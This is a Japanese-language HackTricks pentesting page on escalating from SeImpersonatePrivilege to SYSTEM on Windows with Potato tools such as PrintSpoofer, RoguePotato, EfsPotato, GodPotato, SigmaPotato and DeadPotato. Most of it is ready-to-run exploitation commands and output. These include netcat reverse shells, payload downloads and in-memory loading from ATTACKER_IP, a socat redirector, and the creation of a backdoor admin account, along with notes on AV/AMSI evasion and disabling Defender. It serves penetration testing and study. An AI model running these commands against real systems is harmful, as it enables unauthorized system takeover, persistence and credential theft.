# RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING]
> Windows Server 2019 および Windows 10 build 1809 以降では、**JuicyPotato は動作しません**。ただし、[**PrintSpoofer**](https://github.com/itm4n/PrintSpoofer)、[**RoguePotato**](https://github.com/antonioCoco/RoguePotato)、[**SharpEfsPotato**](https://github.com/bugch3ck/SharpEfsPotato)、[**GodPotato**](https://github.com/BeichenDream/GodPotato)、[**EfsPotato**](https://github.com/zcgonvh/EfsPotato)、[**DCOMPotato**](https://github.com/zcgonvh/DCOMPotato) を使って、**同じ権限を利用し、`NT AUTHORITY\SYSTEM` レベルのアクセス権を取得できます**。この [ブログ記事](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)では、JuicyPotato が動作しなくなった Windows 10 および Server 2019 ホストで、偽装権限を悪用できる `PrintSpoofer` ツールについて詳しく解説しています。<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> 2024～2025 年に頻繁にメンテナンスされている最新の代替ツールとして、メモリ内での/.NET リフレクションの利用と、拡張された OS サポートを追加した SigmaPotato（GodPotato のフォーク）があります。以下の簡単な使用方法と、References にあるリポジトリを参照してください。

背景情報および手動の手法については、関連ページを参照してください。

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}

{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

## <span class="translation-source-anchor" id="requirements-and-common-gotchas"></span>要件とよくある注意点

以下の手法はすべて、次のいずれかの権限を持つコンテキストから、偽装可能な特権サービスを悪用するものです。

- SeImpersonatePrivilege（最も一般的）または SeAssignPrimaryTokenPrivilege
- トークンにすでに SeImpersonatePrivilege がある場合、高い整合性レベルは必要ありません（IIS AppPool、MSSQL など多くのサービスアカウントで一般的です）

権限をすばやく確認します。

```cmd
whoami /priv | findstr /i impersonate
```

運用上の注意:

- シェルが SeImpersonatePrivilege のない制限付きトークンで実行されている場合（一部の状況における Local Service/Network Service でよく見られます）、FullPowers を使ってアカウントのデフォルトの特権を復元してから、Potato を実行してください。例: `FullPowers.exe -c "cmd /c whoami /priv" -z`<sup>[[10]](#references)[[11]](#references)</sup>
- プロセストークンの特権は、同じサービスアカウントまたはログオンセッションに属する別のトークンより少ない場合があります。一部の構成では、同一セッション内の名前付きパイプクライアントによって SeImpersonatePrivilege を持つ別のトークンを利用できることがありますが、サービスに設定された `RequiredPrivileges` と `whoami /priv` は異なるものを示しており、そのようなトークンが利用可能であることの証明にはなりません。偽装経路を検討する前に、実際のトークンを確認してください。
- PrintSpoofer の実行には、Print Spooler サービスが稼働しており、ローカル RPC エンドポイント (spoolss) 経由で到達可能である必要があります。PrintNightmare の後に Spooler が無効化されている強化環境では、RoguePotato/GodPotato/DCOMPotato/EfsPotato を優先してください。
- RoguePotato には、TCP/135 で到達可能な OXID リゾルバーが必要です。外向き通信がブロックされている場合は、リダイレクター/ポートフォワーダーを使用してください（下記の例を参照）。使用するビルドでサポートされているフラグを確認してください。
- EfsPotato/SharpEfsPotato は MS-EFSR を悪用します。1つのパイプがブロックされている場合は、代替パイプ (lsarpc, efsrpc, samr, lsass, netlogon) を試してください。
- RpcBindingSetAuthInfo 中のエラー 0x6d3 は、通常、未知またはサポートされていない RPC 認証サービスを示します。別のパイプ/トランスポートを試すか、対象サービスが稼働していることを確認してください。
- DeadPotato などの「何でも入り」フォークには、ディスクに書き込む追加のペイロードモジュール (Mimikatz/SharpHound/Defender off) がバンドルされています。スリムなオリジナルと比べて、EDR による検知が高まることを想定してください。

## <span class="translation-source-anchor" id="quick-demo"></span>簡単なデモ

### PrintSpoofer

```bash
c:\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.10.10 443 -e cmd"

--------------------------------------------------------------------------------

[+] Found privilege: SeImpersonatePrivilege

[+] Named pipe listening...

[+] CreateProcessAsUser() OK

NULL

```

注:
- -i を使用して現在のコンソールで対話型プロセスを起動するか、-c を使用してワンライナーを実行できます。
- Spooler サービスが必要です。無効になっている場合、これは失敗します。

### RoguePotato

```bash
c:\RoguePotato.exe -r 10.10.10.10 -e "cmd.exe /c whoami" -l 9999
```

[上流の使用方法](https://github.com/antonioCoco/RoguePotato#usage)では、`-e`でコマンドを指定し、`-l`でローカルリゾルバーのポートを選択し、任意の`-c`でCLSIDを選択します。COMのアクティベーションによって、実行ファイルのパスがすでに変更されたサービスが起動した場合、そのサービスはトークンの偽装とは無関係に、変更されたコマンドを実行できます。観測されたSYSTEMでの実行をこの手法によるものと判断する前に、サービスの構成を確認してください。

外向きの135番ポートがブロックされている場合は、リダイレクター上のsocatを使ってOXIDリゾルバーの経路を変更します：<sup>[[9]](#references)</sup>

```bash
# On attacker redirector (must listen on TCP/135 and forward to victim:9999)
socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999

# On victim, run RoguePotato with local resolver on 9999 and -r pointing to the redirector IP
RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c whoami" -l 9999
```

### PrintNotifyPotato

PrintNotifyPotatoは、Spooler/BITSではなく**PrintNotify**サービスを標的とする、2022年後半に公開された新しいCOM悪用プリミティブです。このバイナリはPrintNotify COMサーバーをインスタンス化し、偽の`IUnknown`に差し替えた後、`CreatePointerMoniker`を通じて特権付きコールバックをトリガーします。**SYSTEM**として実行されているPrintNotifyサービスがコールバックすると、プロセスは返されたトークンを複製し、指定されたペイロードを完全な特権で起動します。<sup>[[13]](#references)</sup>

主な運用上の注意点:

* Print Workflow/PrintNotifyサービスがインストールされていれば、Windows 10/11およびWindows Server 2012–2022で動作します（PrintNightmare以降、従来のSpoolerが無効になっていても、このサービスは存在します）。
* 呼び出し元のコンテキストに**SeImpersonatePrivilege**が必要です（IIS APPPOOL、MSSQL、スケジュールされたタスクのサービスアカウントなどで一般的です）。
* 直接コマンドまたは対話モードのいずれかを指定できるため、元のコンソール内に留まることができます。例:

  ```cmd
  PrintNotifyPotato.exe cmd /c "powershell -ep bypass -File C:\ProgramData\stage.ps1"
  PrintNotifyPotato.exe whoami
  ```

* COM のみをベースとしているため、名前付きパイプのリスナーや外部リダイレクターは不要で、Defender が RoguePotato の RPC バインディングをブロックするホスト上でそのまま置き換えて使用できます。

Ink Dragon などの攻撃者は、SharePoint で ViewState RCE を取得した直後に PrintNotifyPotato を実行し、ShadowPad をインストールする前に `w3wp.exe` ワーカーから SYSTEM へ権限を昇格します。<sup>[[14]](#references)</sup>

### SharpEfsPotato

```bash
> SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/c56e1f1f-f91c-4435-85df-6e158f68acd2/\c56e1f1f-f91c-4435-85df-6e158f68acd2\c56e1f1f-f91c-4435-85df-6e158f68acd2
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

C:\temp>type C:\temp\w.log
nt authority\system
```

### EfsPotato

```bash
> EfsPotato.exe "whoami"
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMH's fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]

[+] Current user: NT Service\MSSQLSERVER
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=aeee30)
[+] Get Token: 888
[!] process with pid: 3696 created.
==============================
[x] EfsRpcEncryptFileSrv failed: 1818

nt authority\system
```

ヒント: あるパイプが失敗する、またはEDRがそれをブロックする場合は、他のサポートされているパイプを試してください:

```text
EfsPotato <cmd> [pipe]
  pipe -> lsarpc|efsrpc|samr|lsass|netlogon (default=lsarpc)
```

### GodPotato

```bash
> GodPotato -cmd "cmd /c whoami"
# You can achieve a reverse shell like this.
> GodPotato -cmd "nc -t -e C:\Windows\System32\cmd.exe 192.168.1.102 2012"
```

メモ:
- SeImpersonatePrivilege が存在する場合、Windows 8/8.1～11 および Server 2012～2022 で動作します。
- インストールされているランタイムに一致するバイナリを取得してください（例：Server 2022 の最新環境では `GodPotato-NET4.exe`）。
- 最初の実行プリミティブが短いタイムアウトの webshell/UI の場合は、ペイロードをスクリプトとして配置し、長いインラインコマンドの代わりに GodPotato に実行させてください。<sup>[[12]](#references)</sup>

書き込み可能な IIS webroot からの簡単な配置パターン：

```powershell
iwr http://ATTACKER_IP/GodPotato-NET4.exe -OutFile gp.exe
iwr http://ATTACKER_IP/shell.ps1 -OutFile shell.ps1  # contains your revshell
./gp.exe -cmd "powershell -ep bypass C:\inetpub\wwwroot\shell.ps1"
```

### DCOMPotato

![画像](https://github.com/user-attachments/assets/a3153095-e298-4a4b-ab23-b55513b60caa)

DCOMPotato は、デフォルトで RPC_C_IMP_LEVEL_IMPERSONATE に設定されているサービス DCOM オブジェクトを標的とする 2 つのバリアントを提供します。提供されているバイナリをビルドまたは使用して、コマンドを実行します。

```cmd
# PrinterNotify variant
PrinterNotifyPotato.exe "cmd /c whoami"

# McpManagementService variant (Server 2022 also)
McpManagementPotato.exe "cmd /c whoami"
```

### <span class="translation-source-anchor" id="sigmapotato-updated-godpotato-fork"></span>SigmaPotato（更新版GodPotatoフォーク）

SigmaPotatoは、.NETリフレクションを介したメモリ内実行や、PowerShellリバースシェル用ヘルパーなど、最新の便利な機能を追加します。<sup>[[8]](#references)</sup>

```powershell
# Load and execute from memory (no disk touch)
[System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData("http://ATTACKER_IP/SigmaPotato.exe"))
[SigmaPotato]::Main("cmd /c whoami")

# Or ask it to spawn a PS reverse shell
[SigmaPotato]::Main(@("--revshell","ATTACKER_IP","4444"))
```

2024～2025年ビルド（v1.2.x）の追加特典:
- 組み込みのリバースシェルフラグ `--revshell` と、1024文字のPowerShell制限の撤廃により、長いAMSIバイパス用ペイロードを一度に実行できます。
- リフレクションに適した構文（`[SigmaPotato]::Main()`）に加え、単純なヒューリスティックをかく乱する `VirtualAllocExNuma()` を使った簡易的なAV回避の手法。
- PowerShell Core環境向けに、.NET 2.0を対象にコンパイルされた別個の `SigmaPotatoCore.exe`。

### <span class="translation-source-anchor" id="deadpotato-2024-godpotato-rework-with-modules"></span>DeadPotato（2024年のGodPotato再構成版、モジュール搭載）

DeadPotatoはGodPotatoのOXID/DCOM偽装チェーンを維持しながら、侵入後のヘルパー機能を組み込んでいるため、オペレーターは追加のツールなしですぐにSYSTEM権限を取得し、永続化や情報収集を実行できます。<sup>[[15]](#references)</sup>

共通モジュール（すべてSeImpersonatePrivilegeが必要）:

- `-cmd "<cmd>"` — SYSTEMとして任意のコマンドを起動します。
- `-rev <ip:port>` — 手早くリバースシェルを起動します。
- `-newadmin user:pass` — 永続化のためにローカル管理者アカウントを作成します。
- `-mimi sam|lsa|all` — 認証情報をダンプするためにMimikatzを配置して実行します（ディスクに書き込み、目立ちます）。
- `-sharphound` — SYSTEMとしてSharpHoundの情報収集を実行します。
- `-defender off` — Defenderのリアルタイム保護を切り替えます（非常に目立ちます）。

ワンライナーの例:

```cmd
# Blind reverse shell
DeadPotato.exe -rev 10.10.14.7:4444

# Drop an admin for later login
DeadPotato.exe -newadmin pwned:P@ssw0rd!

# Run SharpHound immediately after priv-esc
DeadPotato.exe -sharphound
```

追加のバイナリが同梱されているため、AV/EDRの検知フラグが増えることが予想されます。ステルス性が重要な場合は、より軽量なGodPotato/SigmaPotatoを使用してください。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [PrintSpoofer – Windows 10およびServer 2019における偽装権限の悪用](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [2] [itm4n/PrintSpoofer](https://github.com/itm4n/PrintSpoofer)
- [3] [antonioCoco/RoguePotato](https://github.com/antonioCoco/RoguePotato)
- [4] [bugch3ck/SharpEfsPotato](https://github.com/bugch3ck/SharpEfsPotato)
- [5] [BeichenDream/GodPotato](https://github.com/BeichenDream/GodPotato)
- [6] [zcgonvh/EfsPotato](https://github.com/zcgonvh/EfsPotato)
- [7] [zcgonvh/DCOMPotato](https://github.com/zcgonvh/DCOMPotato)
- [8] [tylerdotrar/SigmaPotato](https://github.com/tylerdotrar/SigmaPotato)
- [9] [JuicyPotatoはもう使えない？それは昔の話、RoguePotatoの登場](https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/)
- [10] [FullPowers – サービスアカウントのデフォルトのトークン権限を復元](https://github.com/itm4n/FullPowers)
- [11] [HTB: Media — WMPによるNTLM漏えい → NTFSジャンクションでWebルートにRCE → FullPowers + GodPotatoでSYSTEM権限を取得](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [12] [HTB: Job — LibreOfficeマクロ → IIS Webシェル → GodPotatoでSYSTEM権限を取得](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [13] [BeichenDream/PrintNotifyPotato](https://github.com/BeichenDream/PrintNotifyPotato)
- [14] [Check Point Research – Ink Dragonの内部：リレーネットワークと、ステルス性の高い攻撃作戦の内部動作を明らかにする](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [15] [DeadPotato – post-exモジュールを内蔵したGodPotatoの改良版](https://github.com/lypd0/DeadPotato)

{{#include ../../banners/hacktricks-training.md}}
